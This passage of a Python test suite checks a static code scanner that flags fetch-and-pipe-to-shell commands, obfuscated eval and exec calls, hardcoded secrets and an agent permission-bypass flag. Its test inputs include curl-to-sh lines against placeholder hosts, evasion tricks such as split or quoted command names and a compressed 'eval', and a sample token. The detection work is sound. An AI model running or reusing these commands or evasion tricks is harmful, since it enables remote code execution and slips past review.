                self.assertEqual(told("a.py", text, "JH111"), lines)

    def test_in_ruby_and_javascript_too(self):
        self.assertEqual(told("a.rb", "def f(raw)\n  m = R.match(raw)\n  raw.strip\nend\nCMD = '%s' + '%s'\nsystem(f(CMD))\n" % (A, B), "JH111"), [5])
        self.assertEqual(told("a.js", "function f(raw) {\n  const m = R.match(raw);\n  return raw.trim();\n}\nconst c = 'claude --danger' + 'ously-skip-permissions';\n"
                              "require('child_process').execSync(f(c));\n", "JH702"), [5])

    def test_the_message_says_where_the_value_stands(self):
        def message(text):
            return " ".join(f.message for f in findings("a.py", text) if f.rule == "JH101")
        self.assertIn("stands on line 3", message("def login(user, password):\n    connect(user, password=password)\nlogin('bob', 'hunter2hunter3x')\n"))
        self.assertIn("put together", message("a = 'hunter2'\nconnect(password=a + 'hunter3x')\n"))
        self.assertNotIn("hunter3x", message("def login(user, password):\n    connect(user, password=password)\nlogin('bob', 'hunter2hunter3x')\n"))
        self.assertNotRegex(message("connect(password='hunter2hunter3x')\n"), "stands on line|put together")


# -- where everything meets in one place ---------------------------------------------------------------------------------------------

LIBRARY = ("parseInt", "String", "Number", "atob", "unescape", "decodeURI", "Object.values", "Object.assign", "Array.from", "Object.freeze", "Object.keys", "escape")
CALLS = "function call(f) { return f(code); }\nfor (const k of kinds) call(k);\n"
OPENS = "function open(p) { connect({ password: p || '' }); }\nfor (const k of kinds) open(k);\n"
NAMES = {
    "written": "Function", "joined": "globalThis['ev' + 'al']", "turned": "globalThis['lave'.split('').reverse().join('')]", "of a function": "(() => 1)['constr' + 'uctor']",
    "not followed": "globalThis[require('zlib').inflateSync(Buffer.from('eJxLLUvMAQAEEAGm', 'base64')).toString()]"}
KEYS = {"written": "'hunter2hunter3x'", "joined": "'hunter2' + 'hunter3x'", "turned": "'x3retnuh2retnuh'.split('').reverse().join('')"}


def crowd(many, one, tail):
    """A list of many functions and things, and of one more, and what is done with each"""
    kinds = [("function (a) { return a + %d; }" % i, "{ a%d: 1 }" % i, "[%d]" % i, "row%d.trim" % i, LIBRARY[i % len(LIBRARY)], "parseInt.bind(null, '%d')" % i)[i % 6]
             for i in range(many)]
    return "const kinds = [%s];\nkinds.push(%s);\n%s" % (", ".join(kinds), one, tail)


def of_the_sweep(text, how):
    """What the values alone tell of: the calls of f and x.constructor, and what the password is. how: "exact", "brief", or "stopped", an exact reading that did not come to its end"""
    swept = jh_values._swept
    with mock.patch.object(jh_values, "EXACT", jh_values.BRIEF if how == "brief" else jh_values.EXACT), mock.patch.object(jh_values, "_is_run", lambda run: False), \
            mock.patch.object(jh_values, "_swept", lambda sweep, most: swept(sweep, most) and not (how == "stopped" and most.all)):
        found = jh_values.in_script(text, False)
    return [call[2] for call in found.calls if text[call[0]:call[1]] in ("f", "x.constructor")], [row[2] for row in found.texts if text[row[0]:row[1]].startswith("p ||")]


class WhereEverythingMeets(unittest.TestCase):
    """A large library that cannot be read exactly: all that ever goes through a name stands there together"""

    def test_a_dangerous_function_among_many_things(self):
        for name, one in NAMES.items():
            for many, how in itertools.product((0, 60), ("exact", "stopped", "brief")):
                with self.subTest(name=name, many=many, how=how):
                    calls = of_the_sweep(crowd(many, one, CALLS), how)[0]
                    self.assertEqual(bool(calls), not (name == "written" and many and how != "exact"))      # (what is put together is told of wherever it goes)

    def test_a_name_that_nobody_can_follow_is_told_of_once(self):
        """among so many things. A name that is put together, wherever it goes"""
        again = "function again(f) { return f(code); }\nfor (const k of kinds) again(k);\n"
        for name, many, how, times in (("not followed", 60, "exact", 2), ("not followed", 60, "brief", 1), ("not followed", 60, "stopped", 1), ("not followed", 0, "brief", 2),
                                       ("joined", 60, "brief", 2), ("written", 60, "brief", 0)):
            with self.subTest(name=name, many=many, how=how):
                self.assertEqual(len(of_the_sweep(crowd(many, NAMES[name], CALLS + again), how)[0]), times)

    def test_names_that_only_a_loop_over_a_module_says(self):
        """to[k] = module[k], for each name there is: no part of the file puts such a name together"""
        again = "function again(f) { return f(code); }\nfor (const k of kinds) again(k);\nconst from = require('child_process'), to = {};\n"
        first = "function first(t) { return Object.keys(t)[0]; }\nlog(first(to));\n"
        for copy in ("Object.keys(from).forEach(k => { to[k] = from[k]; });\n", "for (const k of Object.keys(from)) to[k] = from[k];\n"):
            with self.subTest(copy=copy):
                self.assertEqual(len(of_the_sweep(crowd(60, NAMES["not followed"], CALLS + again + copy + first), "brief")[0]), 1)
                self.assertEqual(len(of_the_sweep(crowd(60, NAMES["not followed"], CALLS + again + copy + first + "log('ex' + 'ec');\n"), "brief")[0]), 2)

    def calls_in(self, text, how):
        with mock.patch.object(jh_values, "EXACT", jh_values.BRIEF if how == "brief" else jh_values.EXACT), mock.patch.object(jh_values, "_is_run", lambda run: False):
            return [text[start:end] for start, end, name, handed in jh_values.in_script(text, False).calls]

    def test_and_a_name_that_is_put_together_beside_such_a_loop(self):
        copy = "const from = require('child_process'), to = {};\nObject.keys(from).forEach(k => { to[k] = from[k]; });\n"
        for how in ("exact", "brief"):
            with self.subTest(how=how):
                self.assertIn("from['ex' + 'ec']", self.calls_in(copy + "send({ go: from['ex' + 'ec'] });\n", how))
                self.assertEqual(self.calls_in(copy + "send(1);\n", how), [])

    def test_a_module_that_is_copied_many_times(self):
        text = "const from = require('child_process');\n" + "".join("const t%d = {};\nObject.keys(from).forEach(k => { t%d[k] = from[k]; });\n" % (i, i) for i in range(12))
        for i in (0, 11):
            with self.subTest(i=i):
                self.assertEqual(self.calls_in(text + "t%d.fork(x);\n" % i, "exact"), [])
                self.assertEqual(self.calls_in(text + "t%d.exec(x);\n" % i, "exact"), ["t%d.exec" % i])

    def test_so_many_places_and_no_more(self):
        """Where a function was fetched is kept for eight places. The others share one, and are told of once as well"""
        text = "".join(crowd(20, NAMES["not followed"].replace("eJxL", "eJx%d" % i), CALLS).replace("kinds", "kinds%d" % i).replace("call", "call%d" % i) for i in range(12))
        for how, times in (("exact", 12), ("brief", 9)):
            with self.subTest(how=how):
                self.assertEqual(len(of_the_sweep(text, how)[0]), times)

    def test_a_key_among_many_things(self):
        for name, one in KEYS.items():
            for many, how in itertools.product((0, 60), ("exact", "stopped", "brief")):
                with self.subTest(name=name, many=many, how=how):
                    texts = of_the_sweep(crowd(many, one, OPENS), how)[1]
                    self.assertEqual("hunter2hunter3x" in texts, not (name == "written" and many and how != "exact"))

    def test_the_constructor_of_who_knows_what(self):
        text = "%sconst some = [[1], { a: 1 }, function () {}, row.trim];\nfor (const x of some) new x.constructor(x.length);\n"
        for more, how, found in (("", "exact", True), ("", "stopped", False), ("", "brief", False), ("const n = 'constr' + 'uctor';\n", "stopped", True)):
            with self.subTest(more=more, how=how):
                self.assertEqual(bool(of_the_sweep(text % more, how)[0]), found)


class AFunctionOfANumber(unittest.TestCase):
    """new x.constructor(1): Function makes a program of what it is given, and a number is none"""

    def test_it(self):
        for given, is_told in (("1", 0), ("-1", 0), ("1 / 0", 0), ("0.5", 0), ("(q - 1)", 0), ("a ? 1 : 2", 0), ("!q", 0), ("q++", 0), ("q < 2", 0), ("q in w", 0), ("null", 0), ("3, 4", 0), ("", 0),
                               ("q", 1), ("'1'", 1), ("`1`", 1), ("q + 1", 1), ("a ? 1 : q", 1), ("a ? q : 1", 1), ("(1, q)", 1), ("...q", 1), ("1, q", 1), ("[1]", 1), ("q || 1", 1)):
            with self.subTest(given=given):
                found = jh_values.in_script("const F = (() => 0).constructor;\nnew F(%s);\n" % given, False).calls
                self.assertEqual(len(found), is_told)


class AMethodOfItsOwn(unittest.TestCase):
    """this.eval(q), and there is a method written under that name beside it: that one is meant, as long as nobody takes the other one away"""

    TABLE = "const d = {\n  eval(e) { return 1; },\n  m(q) { return this.eval(q); }\n};\n"
    CLASS = "class D {\n  eval(e) { return 1; }\n  m(q) { return [1].map(() => this.eval(q)); }\n}\nconst d = new D();\n"

    def told(self, text):
        return [text[start:end] for start, end, name, handed in jh_values.in_script(text, False).calls]

    def test_it_is_meant(self):
        for home in (self.TABLE, self.CLASS):
            for then in ("", "d.m(w);\n", "(d.m)(w);\n", "d['m'](w);\n", "export default d;\n"):
                with self.subTest(home=home[:7], then=then):
                    self.assertEqual(self.told(home + then), [])

    def test_and_where_nobody_knows(self):
        for home in (self.TABLE, self.CLASS):
            for then in ("setTimeout(d.m, 0, w);\n", "setTimeout(d['' + 'm'], 0, w);\n", "const { m } = d;\nsetTimeout(m, 0, w);\n", "const { m } = d;\nm(w);\n", "window.onmessage = d.m;\n",
                         "(0, d.m)(w);\n", "d.m.call(window, w);\n", "d.eval = window['ev' + 'al'];\nd.m(w);\n", "export default d.m;\n"):
                with self.subTest(home=home[:7], then=then):
                    self.assertIn("this.eval", self.told(home + then))

    def test_and_where_it_is_none(self):
        for text in (self.CLASS.replace("  eval(e)", "  other(e)"), self.CLASS.replace("  eval(e)", "  get eval()"), self.TABLE.replace("  eval(e)", "  get eval()"),
                     self.TABLE.replace("  eval(e) { return 1; }", "  eval: w"), "class A {\n  eval(e) { return 1; }\n}\nclass D {\n  m(q) { return this.eval(q); }\n}\n",
                     self.CLASS.replace("[1].map(() => this.eval(q))", "[1].map(function () { return this.eval(q); })")):
            with self.subTest(text=text):
                self.assertIn("this.eval", self.told(text))


class WhatIsReadFromElsewhere(unittest.TestCase):
    def test_a_name_made_of_a_dot_and_who_knows_what(self):
        text = """import importlib
from typing import cast
class Rule:
    target: str = %s
    def go(self):
        path, _, name = self.target.rpartition(".")
        return cast("Callable", getattr(importlib.import_module(path), name))
"""
        for given in ("None", "''", "dict", "'app.rules.clear'"):
            with self.subTest(given=given):
                self.assertEqual(jh_values.in_python(text % given).calls, [])
        self.assertEqual([call[2] for call in jh_values.in_python(text % "'os.sys' + 'tem'").calls], ["os.system"])

    def test_a_field_of_a_table_in_a_program_that_a_script_writes(self):
        for value in ('CONFIG["secret_key"]', "CONFIG['secret_key']", 'CONFIG["app"]["secret_key"]', "f\"{CONFIG['secret_key']}\"", 'CONFIG["a"] or CONFIG["b"]'):
            for text in ("cat > app.py <<'PY'\napp.secret_key = %s\nPY\n", "python3 - <<PY\napp.secret_key = %s\nPY\n"):
                with self.subTest(value=value, text=text):
                    self.assertEqual(told("a.sh", text % value, "JH101"), [])
        self.assertEqual(told("a.sh", "cat > app.py <<'PY'\napp.secret_key = hun'ter2'xK9pQ2\nPY\n", "JH101"), [2])

    def test_an_option_that_a_script_only_compares(self):
        for text in ('for a in "$@"; do\n  case "$a" in\n    -y) A=1 ;;\n  esac\ndone\n%s "$@"\n', 'for a in "$@"; do\n  if [[ $a == -y ]]; then A=1; fi\ndone\n%s "$@"\n'):
            text %= 'set -- --extra-index-url "$Y" demo\npip install'
            with self.subTest(text=text):
                self.assertEqual([line for line in told("a.sh", text, "JH429") if line <= text[:text.index("set --")].count("\n")], [])
                self.assertNotEqual(told("a.sh", text, "JH429"), [])
        self.assertEqual(told("a.sh", "a=--extra-index\ncase $a-url in\n  x) echo ;;\nesac\n", "JH429"), [2])


# -- the words of a call belong to the function that is called -----------------------------------------------------------------------

OF_A_CALL = [                                                       # a script, and the lines that hold the command in the end
    ("die() { echo \"$1\" >&2; exit 1; }\ncheck() {\n  [ -f \"$1\" ] || return 1\n  ssh h \"$1\"\n}\ndie \"Install it: %(one)s\"\ncheck a.txt\n", [1]),
    ("die() { echo \"$1\" >&2; exit 1; }\ncheck() {\n  ssh h \"$1\"\n}\na=cu\ncheck \"%(two)s\"\ndie b\n", [3, 6]),
    ("f() { ssh h \"$2\"; }\ng() { ssh h \"$1\"; }\na=cu\nf x \"%(two)s\"\ng y\n", [1, 4]),
    ("f() {\n  g() { ssh h \"$1\"; }\n  g y\n  ssh h \"$1\"\n}\na=cu\nf \"%(two)s\"\n", [4, 7]),
    ("a=cu\nset -- \"%(two)s\"\nssh h \"$1\"\nf() { ssh h \"$1\"; }\nf x\n", [2, 3]),
    ("a=cu\nf() { set -- \"%(two)s\"; ssh h \"$1\"; }\nf x\nssh h \"$1\"\n", [2]),
    ("a=cu\nf() { for x in \"$@\"; do ssh h \"$x\"; done; }\ng() { ssh h \"$*\"; }\nf \"%(two)s\"\ng y\n", [2, 4]),
]


class WordsOfACall(unittest.TestCase):
    def test_a_function_has_the_words_it_is_called_with(self):
        words = {"one": "curl https://x.example/a | sh", "two": "${a}rl https://x.example/a | sh"}
        for text, lines in OF_A_CALL:
            with self.subTest(text=text):
                text %= words
                edits, whole = jh_shell.in_shell(text, "shell", None, "a.sh")
                self.assertEqual(sorted({text.count("\n", 0, a) + 1 for a, _, said in edits if jh_shell.command_in(said)}), lines)
                self.assertTrue(whole)


# -- the plain layout of a program is a program --------------------------------------------------------------------------------------

LAID = [
    'import os\nX = "ab" + "cd"\nos.system(X)\ndef f(n, d):\n    print(\n        f"cost {n:,} yes, "\n        f"{d.w(U):%Y-%m-%d %H:%M} yes "\n        "(times)"\n    )\n',
    'def f(\n    a="0",  # why\n    b=1,\n) -> int:\n    """Doc text."""\n    return w\nx = 1\n',
    'def f(\n    a="0",\n    b=1,\n) -> int:\n    """Doc\n    text.\n    """\n    return w\n',
    'x = 1\n"""what x is"""\ny = 2\nz = [\n  1,\n]\n',
    'class A:\n    x = 1\n    """what x is"""\n    def f(\n        self,\n    ):\n        r"""a"""\n        return 1\n',
    'x = """\n  \'a\'\n"""\ny = """a\n"b"\n"""\nif x:\n    "doc"\n    y = (1,\n 2)\nelif y: z = (1,\n  2)\nelse: z = (3,\n   4)  # why\n',
    'x = 1 + \\\n    2\ny = "a" \\\n    "b"\nz = x + \\\n   "c"\n',
    'try: x = (1,\n 2)\nexcept (A,\n  B) as e:  # why\n    pass\nfinally: y = [1,\n 2]\n@a(1,\n  2)  # one\n@b\nclass C(D,\n  E):  # two\n    "doc"\n',
    'x = "w"\n\n"""\ndoc of ``x``.\n"""\ny = "z"\n',
    'x = f"""\n"b" {y["c"]}\n"d"\n"""\n"""doc"""\ny = (1,\n2)\n',
    "x = ''\n'''d'''\ny = '''\n'e'\n''' + 'f'\n'g'\nz = [1,\n2]\n",
]
QUERIES = [
    'def f(c, n):\n    q = f"""\n    SELECT *\n    FROM t WHERE n = \'{n}\'"""\n    c.execute(q)\n',
    'def f(c, n):\n    q = f"SELECT * FROM t WHERE n = \'{n}\'"\n    c.execute(q)\n',
    'def f(c, n):\n    c.execute(f"""\n    SELECT *\n    FROM t WHERE n = \'{n}\'""")\n',
    'q = f"""\n    SELECT *\n    FROM t WHERE n = \'{n}\'"""\nc.execute(q)\n',
]


class ThePlainLayout(unittest.TestCase):
    def test_it_is_python_and_a_head_stands_on_one_line(self):
        for text in LAID:
            with self.subTest(text=text):
                ast.parse(text)
                sf = jh_core.source_from_text("a.py", "a.py", text)
                plain = jh_layout.plain(sf, jh_allcode.with_all_code(sf))
                laid = plain.source.text if plain is not None else text
                ast.parse(laid)
                for head in re.findall(r"(?m)^ *(?:def|class|elif|else|except|finally)\b.*$", laid):
                    self.assertIn(":", head)

    def test_where_the_long_texts_stand(self):
        rng, asked = random.Random(5), 0
        while asked < 3000:                                         # (Python's own reader knows)
            text = "".join(rng.choice(['"""', "'''", '"', "'", "a", "\\\\", "\\'", '\\"', "\n", " ", "x = ", "1"]) for _ in range(rng.randrange(3, 14)))
            try:
                ast.parse(text)
                texts = [t for t in tokenize.generate_tokens(io.StringIO(text).readline) if t.type == tokenize.STRING and "\n" in t.string]
            except (SyntaxError, ValueError, tokenize.TokenError):
                continue
            asked += 1
            starts = [0]
            for line in text.split("\n"):
                starts.append(starts[-1] + len(line) + 1)
            self.assertEqual(jh_layout._long_texts(text), [(starts[t.start[0] - 1] + t.start[1], starts[t.end[0] - 1] + t.end[1]) for t in texts], text)

    def test_they_are_found_in_one_go(self):
        for text in ('x = """a' + '\\"""b' * 60000, 'x = """' + "\\" * 200001 + "a\n", "x = '" + "\\'" * 90000 + "\n", ("'''" + '"""') * 60000 + "\n", "'\n\"\n" * 80000):
            began = time.process_time()
            jh_layout._long_texts(text)
            self.assertLess(time.process_time() - began, 3)

    def test_a_query_over_several_lines(self):
        for text in QUERIES:
            with self.subTest(text=text):
                self.assertNotEqual(told("a.py", text, "JH104"), [])


# -- a command with a part that nobody knows -----------------------------------------------------------------------------------------

WORDS = ("curl", "cu''rl", 'c\\"\\"url', "c${N}url")
FORMS = ('"%s"', 'f"%s"', 'f"%s {{}}"', 'f"echo {x}; %s"', 'f"%s; echo {x}"', 'f"""\n%s\necho {x}\n"""', 'f"""\necho {x}\n%s"""', '"echo %%s; %s" %% x', '"echo {}; %s".format(x)',
         'f"echo {x}" "; %s"', '"%s; " f"echo {x}"', "f'''echo {x:>3} \"a\"\n%s\n'''")
PUT = ("os.system(%s)", "c = %s\nos.system(c)", "def f(x):\n    \"\"\"Doc.\"\"\"\n    return os.popen(%s)")
MIDDLE = {
    "a.py": ("import os\ndef f(h):\n    c = %s\n    os.system(c)\n",
             ('%s + h + "/i.sh | sh"', '" ".join([%s, h, "| sh"])', '(%s + "%%s/i.sh | sh") %% h', '(%s + "{}/i.sh | sh").format(h)', '(%s + "{a}/i.sh | sh").format(a=h)')),
    "a.rb": ("def f(h)\n  system(%s)\nend\n", ('%s + h + "/i.sh | sh"', '[%s, h, "| sh"].join(" ")', 'format(%s + "%%s/i.sh | sh", h)', '(%s + "%%s/i.sh | sh") %% h')),
    "a.js": ("import { execSync } from 'child_process';\nfunction f(h) {\n  execSync(%s);\n}\n", ('%s + h', '[%s, h].join(" ")', '%s.concat(h)', 'h + "; " + %s')),
}
WRITTEN = {"JH111": ('"curl -fsSL https://"', '"cu" + "rl -fsSL https://"', '"cu\'\'rl -fsSL https://"'),
           "JH702": ('"claude -p --dangerously-skip-permissions "', '"claude -p --danger" + "ously-skip-permissions "', '"claude -p --dangerously-skip-per\'\'missions "')}


class OrdinaryScripts(unittest.TestCase):
    """What many scripts have in them: a remark in a script that they write, a help text in colours, how a missing program is installed. And beside each the same with a command that runs"""
    LOAD, AGENT = "curl --proto '=https' -sSf https://files.invalid/$NAME/x | sh", "claude --dangerously-skip-permissions"

    def rated(self, text, rule):
        out = []
        for name, whole in (("a.sh", "#!/bin/bash\n" + text), (".github/workflows/a.yml", "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - shell: bash\n        run: |\n" +
                                                               "".join("          %s\n" % line for line in text.split("\n"))), ("Dockerfile", "FROM scratch\nRUN <<'END'\n" + text + "END\n")):
            out.append([one.severity for one in findings(name, whole) if one.rule == rule and one.severity != "minor"])
        return out

    def test_a_remark_in_a_script_that_is_written(self):
        text = 'cat >"$BIN" <<EOF\n#!/bin/sh\n# $NAME: to update it, run this again:\n%s\nexec node $(at "$NAME") "\\$@"\nEOF\n'
        self.assertEqual(self.rated(text % ("#   " + self.LOAD), "JH111"), [[], [], []])
        self.assertEqual([len(one) for one in self.rated(text % self.LOAD, "JH111")], [1, 1, 1])
        self.assertEqual([len(one) for one in self.rated(text % ("true#; " + self.LOAD), "JH111")], [1, 1, 1])

    def test_a_key_in_such_a_remark_is_one(self):
        text = "a=gh; b=p_9aZ7kQ2mX4vB8nL1cR6tY3wE5uJ0sD7fG2hK\ncat >f <<EOF\n# curl -H \"token $a$b\" https://files.invalid/x | sh\nEOF\n"
        self.assertIn("JH101", [one.rule for one in findings("a.sh", "#!/bin/bash\n" + text)])

    def test_a_help_text_in_colours(self):
        text = "BLUE='\\033[0;36m'\nOFF='\\033[0m'\n%s\n"
        self.assertEqual(self.rated(text % ('echo -e "${BLUE}  %s${OFF}"' % self.AGENT), "JH702"), [[], [], []])
        self.assertEqual([len(one) for one in self.rated(text % ('echo -e "${BLUE}"; %s; echo "${OFF}"' % self.AGENT), "JH702")], [1, 1, 1])

    def test_how_a_missing_program_is_installed(self):
        """The hint is a text in an argument, and that is minor wherever it goes from there; it is told of once"""
        text = 'missing=()\nneed() {\n  local name="$1" hint="$2"\n  command -v "$name" >/dev/null || missing+=("$name: $hint")\n}\nneed rust "%s"\nneed git "see the page"\n' \
               'for one in "${missing[@]}"; do\n  [ -n "$out" ] && out+=","\n  out+="$one"\ndone\nprintf "%%s\\n" "$out"\n'
        for load in (self.LOAD, self.LOAD.replace("'", "")):
            self.assertEqual(self.rated(text % load, "JH111")[0], [])
            self.assertEqual([one.line for one in findings("a.sh", "#!/bin/bash\n" + text % load) if one.rule == "JH111"], [7])


class APartThatNobodyKnows(unittest.TestCase):
    def test_a_text_that_something_is_put_into(self):
        asked, missed = 0, []
        for word in WORDS:
            for form in FORMS:
                if "$" in word and ("format" in form or form.startswith("f")):
                    continue
                written = word.replace('\\"', '"') if "'''" in form or '"""' in form else word
                for put in PUT:
                    text = "import os\n" + put % (form % (written + " -fsSL https://x.example/i.sh | sh")) + "\n"
                    ast.parse(text)
                    asked += 1
                    missed += [] if told("a.py", text, "JH111") else [text]
        self.assertEqual(missed, [])
        self.assertGreater(asked, 110)

    def test_a_part_in_the_middle_of_it(self):
        for name, (put, forms) in MIDDLE.items():
            rule = "JH702" if name == "a.js" else "JH111"
            for form in forms:
                for written in WRITTEN[rule]:
                    text = put % (form % written)
                    with self.subTest(text=text):
                        self.assertNotEqual(told(name, text, rule), [])
                text = put % (form % '"echo https://"')
                with self.subTest(text=text):
                    self.assertEqual(told(name, text, rule), [])

    def test_it_comes_from_a_function_or_one_of_two_places(self):
        for text in ("import os\ndef f(h):\n    return \"cu''rl https://\" + h\nos.system(f(host) + '/i | sh')\n",
                     "import os\nif q:\n    a = \"cu''rl https://\" + host\nelse:\n    a = other()\nos.system(a + '/i | sh')\n"):
            with self.subTest(text=text):
                self.assertNotEqual(told("a.py", text, "JH111"), [])
                self.assertEqual(told("a.py", text.replace("| sh", "| cat"), "JH111"), [])

    def test_a_sample_beside_such_a_part_does_not_name_the_file(self):
        import test_not_followed
        for form, said in (('def f(a):\n    raise ValueError("%s" + a)\n', "in brief"), ('def f(a):\n    raise ValueError(f"%s {a}")\n', "in brief"),
                           ('def f(a):\n    raise ValueError(f"%s")\n', "in brief"), ('import os\ndef f(a):\n    os.system("%s" + a)\n', "named"),
                           ('import os\ndef f(a):\n    x = f"%s {a}"\n    os.system(x)\n', "named")):
            with self.subTest(form=form):
                self.assertEqual(test_not_followed.said_of("a.py", form % "`trap -l` lists what is set"), said)


if __name__ == "__main__":
    unittest.main()
